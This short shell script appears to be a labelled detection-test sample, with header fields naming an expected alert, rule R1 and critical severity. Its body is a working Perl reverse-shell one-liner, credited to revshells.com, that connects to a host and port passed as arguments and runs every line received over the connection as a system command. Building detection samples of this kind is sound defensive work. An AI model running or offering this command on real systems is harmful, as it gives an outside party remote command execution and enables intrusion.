#!/bin/sh
# @file perl-io-system.sh
# @brief A perl that left its parent reads lines from the connection and runs each with system, which inherits the connection.
# @author Santiago Caicedo
#
# source: revshells.com, Perl no sh
# mode: reverse-tcp
# needs: perl
# expect: alert
# rule: R1
# severity: critical

exec perl -MIO -e '$p=fork;exit,if($p);$h=shift;$q=shift;$c=new IO::Socket::INET(PeerAddr,"$h:$q");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;' "$1" "$2"
